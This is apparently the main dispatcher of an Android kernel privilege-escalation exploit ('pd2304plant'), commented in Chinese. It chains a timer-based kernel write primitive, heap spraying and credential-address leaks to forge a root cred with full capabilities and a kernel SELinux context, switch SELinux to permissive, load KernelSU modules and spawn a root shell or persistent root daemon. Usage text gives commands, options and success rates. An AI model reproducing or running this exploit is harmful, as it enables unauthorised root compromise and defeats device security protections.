	 *   假 tsec sid=kernel、user=root_user、user_ns/ucounts/group_info 全填真值）
	 *   盖在受害 node 上，并把 task->cred 写成 node（自指，安全）。
	 *
	 * 然后 holder 自己 setresgid(0,0,0)+setresuid(0,0,0)：
	 *   这两个走 prepare_creds() -> 拷出一份【真 cred_jar 对象】，
	 *   real_cred 与 cred 归一化，security 也分到真 blob（sid=kernel）
	 *   ⇒ 之后 execve 不会再碰 BUG_ON(task->cred != old)，也不会吃 vr。
	 *
	 * 最后 execve sh -i。因为假 cred 的 cap_bset 也是 FULLCAP，
	 * exec 时 cap_bprm_creds_from_file() 会把 bset 并进 permitted，
	 * 所以新 shell 的 CapBnd/CapEff 都是 0x1ffffffffff（参考项目实测值）。
	 *
	 * 【为什么不顺便打 selinux 零写】
	 * 假 cred 的 cred->security 已经指到一个 sid=SECINITSID_KERNEL(1) 的
	 * 假 task_security_struct，SELinux 对所有检查都会当“内核自己”放行，
	 * 比 permissive 更直接。多打一发零写只在额外污染一次
	 * root->rb_node = target（build_payload_zero_all 的副产物），不划算。
	 * 真需要 permissive： 先单独跑 pd2304plant sel，再跑 fakeshell
	 */
	if (argc > 1 && !strcmp(argv[1], "fakeshell")) {
		g_post = P_SHELL;
		g_post_given = 1;
		g_fake_md = 2;
		argv[1] = (char *) "fake";
	}
	/*
	 * ksud：【推荐】一发 capeff 然后直接 fork+exec ksud late-load
	 *
	 * 与 insmod 的区别：不自己加载 .ko，完全交给 ksud。
	 * 参考实现就是这么干的：ksud late-load 自己去解析已安装管理器
	 * 的 lib/arm64/libksud.so 并加载匹配版本的内核模块。
	 *
	 * 为什么不自己先 insmod：那个 .ko 必须与内核版本严格匹配，
	 * 我们不知道设备上是哪个；ksud 知道（它读 App 的目录）。
	 *
	 * 用法：
	 *   adb push ksud /data/local/tmp/ksud && chmod 755
	 *   pd2304plant ksud
	 *   pd2304plant ksud --then 'ksud --version'   # 换命令
	 */
	if (argc > 1 && !strcmp(argv[1], "capcheck")) {
		return capcheck_mode();
	}
	if (argc > 1 && !strcmp(argv[1], "ksud")) {
		g_creds_mask = CR_CAPEFF;
		g_creds_given = 1;
		g_post = P_THEN;
		g_post_given = 1;
		if (!g_then_cmd)
			g_then_cmd = KSUD_LATE_LOAD;
		argv[1] = (char *) "root";
	}
	/*
	 * pwn：uid 0 + caps，然后加载 .ko（4 发）
	 *
	 * 比 insmod 多打三发 uid，成功率 0.6^3 倍地低；
	 * 只有当 .ko 放在 shell 读不到的路径时才需要。
	 */
	if (argc > 1 && !strcmp(argv[1], "pwn")) {
		g_creds_mask = CR_UID | CR_EUID | CR_FSUID | CR_CAPEFF;
		g_creds_given = 1;
		g_post = P_INSMOD;
		g_post_given = 1;
		if (argc > 2 && argv[2][0] != '-')
			g_ko_path = argv[2];
		else
			g_ko_path = "/data/local/tmp/kernelsu.ko";
		if (!g_then_cmd)
			g_then_cmd = KSUD_LATE_LOAD;
		argv[1] = (char *) "root";
	}

	{
		struct rlimit rl;

		if (!getrlimit(RLIMIT_NOFILE, &rl)) {
			rl.rlim_cur = rl.rlim_max;
			if (rl.rlim_cur > 65536)
				rl.rlim_cur = 65536;
			(void) setrlimit(RLIMIT_NOFILE, &rl);
		}
	}

	raw = malloc(48u << 20);
	if (!raw)
		return 1;
	if (argc > 1 && !strcmp(argv[1], "cpu") && argc > 2)
		g_cpu = atoi(argv[2]);
	for (int i = 1; i + 1 < argc; i++) {
		if (!strcmp(argv[i], "--slide"))
			g_slide = strtoull(argv[i + 1], NULL, 16);
		else if (!strcmp(argv[i], "--panic-addr"))
			g_panic_addr = strtoull(argv[i + 1], NULL, 16);
		else if (!strcmp(argv[i], "--spray-mb"))
			g_spray_mb = atoi(argv[i + 1]);
		else if (!strcmp(argv[i], "--page-alloc-id"))
			g_page_id_alloc = atoi(argv[i + 1]);
		else if (!strcmp(argv[i], "--page-free-id"))
			g_page_id_free = atoi(argv[i + 1]);
		else if (!strcmp(argv[i], "--base"))
			g_base_override = strtoull(argv[i + 1], NULL, 16);
		else if (!strcmp(argv[i], "--attempts"))
			g_attempts = atoi(argv[i + 1]);
		else if (!strcmp(argv[i], "-t") && argv[i + 1]) {
			long v = strtol(argv[i + 1], NULL, 0);

			if (v < -128 || v > 255) {
				fprintf(stderr,
					"-t: offset must fit in 8 bits (got %s)\n",
					argv[i + 1]);
				return 2;
			}
			if (v > 127)
				v -= 256;	/* u8 写法：249 == -7 */
			g_sel_off = (int) v;
		}
		else if (!strcmp(argv[i], "--settle"))
			g_settle_ms = atoi(argv[i + 1]);
		else if (!strcmp(argv[i], "--layout"))
			g_layout_tile = strcmp(argv[i + 1], "slot") ? 1 : 0;
		else if (!strcmp(argv[i], "--arm"))
			g_arm_all = strcmp(argv[i + 1], "single") ? 1 : 0;
		else if (!strcmp(argv[i], "--vr-tries"))
			g_vr_tries = atoi(argv[i + 1]);
		else if (!strcmp(argv[i], "--creds") && argv[i + 1]) {
			int bad = creds_parse(argv[i + 1], &g_creds_mask);

			g_creds_given = 1;
			if (bad)
				logf("[!] --creds 里有 %d 个无法识别的名字\n",
				     bad);
		} else if (!strcmp(argv[i], "--what") && argv[i + 1]) {
			g_one_what = argv[++i];
		} else if (!strcmp(argv[i], "--then") && argv[i + 1]) {
			g_then_cmd = argv[++i];
		} else if (!strcmp(argv[i], "--tries") && argv[i + 1]) {
			g_fake_tries = atoi(argv[++i]);
			if (g_fake_tries < 1)
				g_fake_tries = 1;
			if (g_fake_tries > 8)
				g_fake_tries = 8;
		}
	}
	/* 无参开关单独扫一遍：带值循环的 i+1<argc 会让最后一个裸开关漏掉 */
	for (int i = 1; i < argc; i++) {
		if (!strcmp(argv[i], "--no-sel"))
			g_no_sel = 1;
		else if (!strcmp(argv[i], "--full"))
			g_full = 1;
		else if (!strcmp(argv[i], "--with-sel"))
			g_with_sel = 1;
		else if (!strcmp(argv[i], "--no-vr"))
			g_no_vr = 1;
		else if (!strcmp(argv[i], "--with-vr"))
			g_with_vr = 1;	/* 实验用：默认不打 vr（不可回读且实测清了也没用） */
		else if (!strcmp(argv[i], "--no-euid"))
			g_only_uid = 1;   /* 兼容旧名：等价于 --only-uid */
		else if (!strcmp(argv[i], "--only-uid"))
			g_only_uid = 1;
		else if (!strcmp(argv[i], "--post") && i + 1 < argc) {
			const char *v = argv[++i];

			g_post_given = 1;
			if (!strcmp(v, "exit"))
				g_post = P_EXIT;
			else if (!strcmp(v, "true"))
				g_post = P_TRUE;
			else if (!strcmp(v, "lower"))
				g_post = P_LOWER;
			else if (!strcmp(v, "shell"))
				g_post = P_SHELL;
			else if (!strcmp(v, "setid"))
				g_post = P_SETID;
			else if (!strcmp(v, "rootd"))
				g_post = P_ROOTD;
			else if (!strcmp(v, "insmod"))
				g_post = P_INSMOD;
			else
				g_post = P_SH;
		}
	}
	if (g_page_id_alloc)
		g_t_page_alloc = (unsigned) g_page_id_alloc;
	if (g_page_id_free)
		g_t_page_free = (unsigned) g_page_id_free;
	if (g_base_override) {
		g_base = g_base_override;
		logf("[+] base 手动指定 = %#llx\n", g_base);
	}
	/*
	 * 几何自检（上机第一眼就该看到这几行）：
	 *   PBASE 必须等于 SEND_HEAD(384)，且等于 ghostkey.c 的 SPRAY_HEAD。
	 *   一旦有人再给 FRAG_SLIDE 加值，这里会出现非 384，直接停手重看注释。
	 */
	logf("[geo] build=20261201-fix32 SEND_HEAD=%u FRAG_SLIDE=%u PBASE=%u "
	     "SEND_LEN=%u SOCKBUF=%u OBJ_PER_SLAB=%u NODE_OFF=%u KITIMER=%u\n",
	     (unsigned) SEND_HEAD, (unsigned) FRAG_SLIDE, (unsigned) PBASE,
	     (unsigned) SEND_LEN, (unsigned) SOCKBUF, (unsigned) OBJ_PER_SLAB,
	     (unsigned) NODE_OFF, (unsigned) KITIMER_SIZE);
	if (PBASE != SEND_HEAD) {
		logf("[!] PBASE != SEND_HEAD：24 步长网格已相对 node 平移 "
		     "%u 字节，写一定落不了地。拒绝运行。\n",
		     (unsigned) (PBASE - SEND_HEAD));
		return 2;
	}
	/*
	 * panic_on_warn：这不是“参考信息”，是判别工具。
	 *
	 * timerqueue_del / posix_cpu_timer 路径里散布着 WARN_ON_ONCE。
	 * 只要 panic_on_warn=1，任何一次 WARN 都会【直接重启且不落 oops】，
	 * 而日志的表现恰好就是“停在 [reap] 那一行、没有任何后续”。
	 *
	 * 所以每次跑都把它打出来：
	 *   =0 -> 停在 [reap] 就是真的卡死（软锁/野指针），与 WARN 无关
	 *   =1 -> 先怀疑 WARN，与 rb_leftmost / slab 布局都无关
	 */
	{
		char pb[16] = {0};

		if (read_first_line("/proc/sys/kernel/panic_on_warn", pb,
				    sizeof pb) >= 0) {
			int pv = atoi(pb);

			if (pv)
				logf("[!] panic_on_warn=%d：任何一次 WARN 都会直接重启，"
				     "且不落 oops。\n[!]   若日志停在 [reap] 而没有后续，"
				     "优先怀疑 WARN，而不是我们的写。\n", pv);
			else
				logf("[i] panic_on_warn=0\n");
		} else {
			logf("[?] 读不到 /proc/sys/kernel/panic_on_warn\n");
		}
	}
	pin(g_cpu);

	enable_events();
	ensure_pool();
	/* pin 必须在任何进程可能先死之前启动；它只继承 fd，不参与漏洞链 */
	if (getenv("PD2304_PIN"))
		pin_start();
	ensure_raw();
	kick_rss();
	usleep(50000);
	if (calibrate_ids(raw) != 0 && !g_t_page_alloc)
		logf("[!] page 事件 id 标定失败：涉及 reap 的模式会被拒绝，见 --page-alloc-id\n");

	if (argc > 1 && !strcmp(argv[1], "probe")) {
		if (!g_base)
			g_base = calibrate_base(raw);
		logf("\n  MemTotal=%llu KB\n", mem_total_kb());
		logf("  base (固定) = %#llx   -> pfn = (VA - base) >> 12\n", g_base);
		logf("  vr      alias = %#llx\n", ALIAS_SYS_EXIT_FUNCS);
		logf("  selinux alias = %#llx\n", (ALIAS_SELINUX_STATE + (unsigned long long) (long long) g_sel_off));
		logf("  init_cred     = %#llx\n", ALIAS_INIT_CRED);
		return 0;
	}

	logf("[+] pid=%d cpu=%d\n", (int) getpid(), g_cpu);
	/*
	 * site 过滤器自检：不跑漏洞，只创建 64 个 timer 然后数一遍。
	 * 如果 timer_recs==0 而 alloc108>0，就是过滤器常量错了，不是事件问题。
	 */
	if (argc > 1 && !strcmp(argv[1], "siteprobe")) {
		struct sigevent ev;
		unsigned long long ptrs[64], site0 = 0;
		int made = 0, c;
		long n;

		memset(&ev, 0, sizeof(ev));
		ev.sigev_notify = SIGEV_NONE;
		trace_start();
		for (int i = 0; i < 64; i++) {
			timer_t t;

			if (timer_create(CLOCK_MONOTONIC, &ev, &t))
				break;
			made++;
		}
		usleep(2000);
		trace_stop();
		n = read_cpu(g_cpu, raw, 32u << 20);
		c = n > 0 ? scan_timer_allocs(raw, (size_t) n, (int) getpid(),
					      ptrs, 64, &site0) : 0;
		logf("  made=%d raw=%ld timer_recs=%d site_hits=%d alloc108=%d\n",
		     made, n, c, n > 0 ? count_site_hits(raw, (size_t) n,
							 (int) getpid()) : 0,
		     n > 0 ? count_alloc108(raw, (size_t) n, (int) getpid()) : 0);
		if (site0) {
			unsigned long long sl = site0 - STATIC_TIMER_SITE;

			logf("  site=%#llx  slide=%#llx  2MB对齐=%s\n", site0, sl,
			     (sl & 0x1fffffULL) ? "否" : "是");
		}
		for (int i = 0; i < c && i < 6; i++)
			logf("  ptr[%d]=%#llx  page=%#llx  slot=%llu\n", i,
			     ptrs[i], ptrs[i] & ~0x1fffULL,
			     ((ptrs[i] & 0x1fffULL) / KITIMER_SIZE));
		return 0;
	}
	if (argc > 1 && !strcmp(argv[1], "test")) {
		struct plant_res r;

		g_self_test = 1;
		if (need_slide())
			return 2;
		/*
		 * 多次尝试，每次之间 drain。
		 * 参考实现在 fake 阶段就是这么做的（8 次），理由是“不排空的话
		 * buffer 一直满，后续 send() 全 EAGAIN，喷洒连一个新页都抢不到”。
		 * test 阶段之前只打一次，等于把全部希望寄在唯一一个 15 秒窗口上。
		 */
		for (int a = 0; a < g_attempts; a++) {
			memset(&r, 0, sizeof(r));
			logf("[test] attempt %d/%d\n", a + 1, g_attempts);
			run_plant(0, 2, &r, raw);
			if (r.ok)
				break;
			drain_pool();
		}
		return 0;
	}
	if (argc > 1 && !strcmp(argv[1], "ztest")) {
		struct plant_res r;

		g_self_test = 2;
		if (need_slide())
			return 2;
		memset(&r, 0, sizeof(r));
		run_plant(0, 0, &r, raw);
		return 0;
	}
	if (argc > 1 && !strcmp(argv[1], "uname")) {
		struct plant_res r;
		char b0[64] = {0}, b1[64] = {0}, pb[16];
		int pv = -1;

		if (read_first_line("/proc/sys/kernel/panic_on_warn", pb, sizeof pb) >= 0)
			pv = atoi(pb);
		logf("=== uname: 写 init_uts_ns.nodename 别名 %#llx ===\n",
		     ALIAS_UTS_NODENAME);
		logf("  panic_on_warn=%d\n", pv);
		if (pv == 1) {
			/*
			 * 自指节点的 RB_EMPTY_NODE() 为真，timerqueue_del 开头的
			 * WARN_ON_ONCE 一定会响；panic_on_warn=1 时那就是直接重启。
			 */
			logf("[-] panic_on_warn=1，拒绝运行\n");
			return 1;
		}
		gethostname(b0, sizeof b0 - 1);
		logf("  before: \"%s\"\n", b0);
		for (int a = 0; a < g_attempts; a++) {
			memset(&r, 0, sizeof r);
			logf("[uname] attempt %d/%d\n", a + 1, g_attempts);
			run_plant(ALIAS_UTS_NODENAME, 2, &r, raw);
			memset(b1, 0, sizeof b1);
			gethostname(b1, sizeof b1 - 1);
			logf("  after : \"%s\"\n", b1);
			if (strcmp(b0, b1)) {
				logf("[+] PROVEN: nodename 变了 -> rb_erase 真的写到了目标地址\n");
				return 0;
			}
			drain_pool();
		}
		logf("[-] nodename 未变 -> rb_erase 没在我们的 payload 上跑过\n");
		logf("[-] \n");
		return 1;
	}
	if (argc > 1 && !strcmp(argv[1], "vr"))
		return vr_mode(raw);
	/*
	 * Options may come before the verb ("-t N sel", "--page-alloc-id N sel"):
	 * the sel-only gate above accepts "sel" anywhere in argv, so honour it here
	 * instead of requiring argv[1] == "sel".
	 */
	if (argc > 1) {
		for (int i = 1; i < argc; i++)
			if (!strcmp(argv[i], "sel"))
				return sel_mode(raw);
	}
	if (argc > 1 && !strcmp(argv[1], "sel"))
		return sel_mode(raw);
	/*
	 * root：只在【裸 root】（后面没参数、也不经任何别名）时走新路。
	 * 别名（rootd/shell/caps/setid/...）都会把 g_creds_given 置 1，
	 * 它们继续走旧的 4~5 发逐字段写路线。
	 */
	if (argc == 2 && !strcmp(argv[1], "root") && !g_creds_given)
		return root_flow(raw);
	if (argc > 1 && !strcmp(argv[1], "fake"))
		return fake_mode(raw);
	if (argc > 1 && !strcmp(argv[1], "zero")) {
		unsigned long long t = argc > 2 ? strtoull(argv[2], NULL, 16) : 0;

		if (!t) {
			logf("[!] zero <addr>\n");
			return 2;
		}
		return zero_mode(t, raw);
	}
	if (argc > 1 && !strcmp(argv[1], "leak")) {
		unsigned long long cred = 0, task = 0;
		pid_t C = -1;
		int go_fd = -1, st_fd = -1;

		/*
		 * base/slide 失败不再中止：leak_cred 根本不需要 base。
		 * 先把它跑完，把 cred/task 拿到手，再说 base。
		 */
		if (!g_base)
			g_base = calibrate_base(raw);
		prefill_timers(PREFILL_TIMERS);
		cred = leak_cred(raw, &C, &go_fd, &st_fd, &task);
		logf("\n  base  = %#llx (固定)\n  slide = %#llx (仅供参考)\n", g_base,
		     g_slide);
		logf("  task  = %#llx\n  cred  = %#llx\n", task, cred);
		logf("  task->cred 写入点 = %#llx\n",
		     task ? task + OFF_TASK_CRED : 0ULL);
		logf("  vr target         = %#llx\n", ALIAS_SYS_EXIT_FUNCS);
		logf("  selinux target    = %#llx\n", (ALIAS_SELINUX_STATE + (unsigned long long) (long long) g_sel_off));
		logf("  panic_on_warn     = %#llx\n", ALIAS_PANIC_ON_WARN);
		logf("  panic 读数        = ");
		{
			char pb[16];

			if (read_first_line("/proc/sys/kernel/panic_on_warn", pb,
					    sizeof pb) >= 0)
				logf("%s\n", pb);
			else
				logf("?\n");
		}
		if (C > 0) {
			close(go_fd);
			close(st_fd);
			kill(C, SIGKILL);
			waitpid(C, NULL, 0);
		}
		return 0;
	}
	if (argc > 1 && !strcmp(argv[1], "selinux"))
		return sel_mode(raw);
	if (argc > 1 && !strcmp(argv[1], "credonly"))
		return credonly_mode(raw);
	/*
	 * ============ one：单发隔离测试 ============
	 *
	 * 目的：把“四发之间的相互影响”和“某一发的 payload 本身”分开。
	 * 它只是把 --creds 换成一个字段，然后走和 root 完全相同的代码路径，
	 * 不新增任何原语、不改任何现有模式的行为。
	 *
	 *   one --what uid    1 发零写（pc=0）   -> 验“零写本身安全”
	 *   one --what user   1 发 mode 3（pc≠0，页内 node）-> 验旧路单发
	 *   one --what uroot  1 发 mode 3（pc=root_user）  -> 验今天死的那一发
	 *
	 * 默认 post=exit（不 exec）——单发测试关心的只是 reap 活不活。
	 * 注意：它不是 root，不会去 prune，也不会因为“已经是 0”而跳协议。
	 */
	if (argc > 1 && !strcmp(argv[1], "one")) {
		unsigned m;

		if (!g_one_what) {
			logf("[!] one --what <uid|euid|fsuid|suid|bset|user|uroot>\n");
			return 2;
		}
		m = (unsigned) creds_bit(g_one_what);
		if (!m || m == CR_FAKE) {
			logf("[!] one 不支持 %s。单发测试只接受单字段；\n",
			     g_one_what);
			logf("[!]   整块 cred 替换用：pd2304plant credonly\n");
			return 2;
		}
		g_creds_mask = m;
		g_creds_given = 1;
		if (!g_post_given)
			g_post = P_EXIT;	/* 没给 --post 时，单发测试不 exec */
		/*
		 * user / uroot 两发会把 cred->user 指向我们喷洒的页。
		 * 如果打完就 drain，holder 退出时 put_cred 会读到已回收的页。
		 * 单发测试很快就结束，不 drain 的代价可以忽略（进程退出时一起放）。
		 */
		if (m & (CR_USER | CR_UROOT))
			g_hold_pages = 1;
		logf("[one] 单发隔离测试：--creds %s\n",
		     g_one_what);
		logf("[one] post=%s；跑完看的是 plant1 reaped 活不活\n",
		     post_name());
		return root_mode(raw);
	}
	if (argc > 1 && !strcmp(argv[1], "root")) {
		/*
		 * 先做一次零成本的只读检查：哪些字段已经是目标值就不打了。
		 * 全部已满足时直接短路（不然会重跑整条漏洞链，白担风险）。
		 */
		if (creds_prune_done()) {
			if (g_post == P_SHELL || g_post == P_SETID) {
				logf("[+] 已经是 root，直接进 shell\n");
				exec_root_shell();
				return 1;
			}
			if (g_post == P_ROOTD) {
				logf("[+] 已经是 root，直接转常驻守护\n");
				rootd_run();
				return 1;
			}
			logf("[+] 已是目标状态，post=%s 无需执行，退出\n",
			     post_name());
			return 0;
		}
		return root_mode(raw);
	}
	if (argc > 1 && !strcmp(argv[1], "credleak"))
		return credleak_mode(raw);
	if (argc > 1 && !strcmp(argv[1], "sites"))
		return sites_mode(raw);

	logf("usage: %s {shell|caps|rootd|su|rootd-stop|root|probe|sites|leak|...}\n",
	     "pd2304plant");
	logf("  root   【推荐·对标 miro】一行拿到 permissive + FULLCAP 的 root shell\n"
	     "         假 cred -> rootd -> shell；退出 shell 后 rootd 继续常驻\n"
	     "         收尾：pd2304plant clean\n"
	     "         注：`root <选项>` 仍走旧的 4~5 发逐字段写路线\n");
	logf("  shell  【一条命令直接给 root shell】\n"
	     "         = root --creds uid,euid,fsuid,bset,user --post shell\n"
	     "         user 那一发是必需的：不给 cred->user 换成\n"
	     "         页内假 user_struct，execve 就会吃 vr 判据② 的 SIGKILL(9)\n");
	logf("  caps   目前与 shell 完全相同\n");
	logf("  rootd  同 shell 的 cred 但转常驻守护\n");
	logf("  su [-c \"cmd\"]   连常驻 daemon；rootd-stop 让它退出\n");
	logf("  sites  量出 timer/cred/task 三个常量\n");
	logf("  credleak  只验证 cred 地址能拿到\n");
	logf("  one --what X   【单发隔离测试】只打 1 发，不跑前面三发改 uid\n"
	     "         X = uid|euid|fsuid|suid|bset|user|uroot|capeff\n"
	     "         one --what uid    1 发零写\n"
	     "         one --what user   1 发 mode 3\n"
	     "         one --what capeff 1 发 mode 3，写 cred+0x34\n"
	     "         one --what uroot  【已知必死】pc=root_user 会污染 rb_leftmost，\n"
	     "                           需 PD2304_UROOT=1 才能跑，仅作对照\n"
	     "         默认 post=exit；跑完只看 plant1 reaped 活不活\n");
	logf("  setid  【两发】uid+user 后由 holder 调 setresuid(0,0,0) 补齐\n"
	     "         = root --creds uid,user --post setid\n"
	     "         得到完整 0 0 0 0，成功率约 0.6^2\n");
	logf("  dacroot【两发】只写 euid+fsuid，不碰 user\n"
	     "         = root --creds euid,fsuid --post shell，id 显示 uid=2000\n");
	logf("  capready 【一发】往真 cred 的 cap_effective 里塞 0xffffffXX\n"
	     "         = root --creds capeff --post exit\n"
	     "         得到 CAP_SYS_MODULE(16) / CAP_SYS_ADMIN(21) \n"
	     "         + 其余位 8..31；CapEff 可回读，这是拿 caps 的正路\n");
	logf("  ksud    【一键·一发·推荐】capeff 后直接跑 ksud late-load\n"
	     "         ksud 自己会去管理器 App 里找并加载匹配的 .ko\n"
	     "         用法： adb push ksud /data/local/tmp/ ; chmod 755\n"
	     "                pd2304plant ksud\n");
	logf("  insmod [ko]  【一发】自己 init_module，成功后跑 ksud late-load\n"
	     "         默认 /data/local/tmp/kernelsu.ko\n"
	     "         --then <cmd> 换命令；--then \"\" 不跑\n");
	logf("  pwn [ko]     【一键·四发】uid 0 + caps 再 init_module\n"
	     "         只当 .ko 在 shell 读不到的路径时才需要\n");
	logf("  fakeshell 【一条命令】整块假 cred → uid=0 + FULLCAP 的 root shell\n"
	     "         参考项目同款：假 cred 铺在受害 node 上，task->cred = node\n"
	     "         \n"
	     "         【必需】先跑 selinux stage 1：\n"
	     "         cred 一换，子进程 SID=kernel，enforcing 下写管道/exec 全 EACCES，\n"
	     "         参考实现的握手在该状态必失联。\n"
	     "         【成功后的 post】直接 execve(/system/bin/sh -i)：\n"
	     "         提示符就是 root；敲 exit 才回退。\n"
	     "         要跑 ksud 请用：pd2304plant ksud / insmod [ko]\n"
	     "         失效时看 [chk] 那行的 exit：200=命中，201=根本没写到\n");
	logf("  clean   【收尾】把内核全局状态改回去：删 tracefs trigger、还原\n"
	     "         buffer_size_kb、删临时脚本、SELinux 回 enforcing\n"
	     "         必须在 root shell exit之后再跑\n"
	     "         clean keep-selinux  只清前面几项，保留 permissive\n"
	     "         ✗ 不要 kill 还活着的 pd2304plant：页回 buddy 才是真会崩的\n");
	logf("  credonly  【已封】用 task->cred → page+0x1f00 的假 cred\n"
	     "         pc != node ⇒ 必污染 rb_leftmost ⇒ 100%% 死在 reap\n"
	     "         正确的整块 cred 替换就是上面的 fakeshell\n");
	logf("  root 默认 4 发：uid -> euid -> fsuid -> user\n");
	logf("  root --creds A,B,C   按字段选打：uid|suid|euid|fsuid|bset|user|rootuser\n"
	     "        uid,euid,fsuid,user      【默认/已验证】页内假 user_struct\n"
	     "                                  shell 路径会自动 spawn pd2304pin 钉页，\n"
	     "                                  所以父进程被 kill 也不 UAF\n"
	     "        rootuser                 已封，\n"
	     "                                  要试需 PD2304_UROOT=1\n"
	     "        euid,fsuid               退路：uid 保持 2000，两发全零写\n"
	     "        【切勿】写了 uid 却不写 user/rootuser，又不带 --post exit：\n"
	     "        vr 判据①必败 => SIGKILL(9)\n"
	     "        \n");
	logf("  root --creds cred   整块伪造 cred\n"
	     "        一次把 cred 里的 uid/euid/suid/fsuid 全换 0、cap_* 全 FULLCAP、\n"
	     "        security 指向页内假 tsec\n"
	     "        与逐字段写互斥\n"
	     "        判据是硬回读：/proc/<pid>/status 出现 Uid 0 0 0 0 且 CapEff 满\n");
	logf("  root --only-uid  等价 --creds uid\n");
	logf("  root --full      默认 4 发再加 suid\n");
	logf("  root --with-sel  先打 selinux\n");
	logf("  root --with-vr   已作废：本机 vr 不挂 sys_exit，写 funcs 无效\n");
	logf("  root --post X    5 秒后做什么：shell(默认)|setid|rootd|sh|exit|true|lower\n"
	     "        shell  = execve(sh -i)，【默认】直接拿到 root shell\n"
	     "        setid  = 先 setresuid(0,0,0) 再进 shell\n"
	     "                 仅在已用 fake 换上假 cred、或 vr 已打哑时才安全\n"
	     "        rootd  = 不 exec，转常驻守护，之后用 `su` 反复连\n");
	logf("  重跑安全：每次植入前会先读 /proc/self/status，已满足的字段自动跳过\n");
	return 2;
}
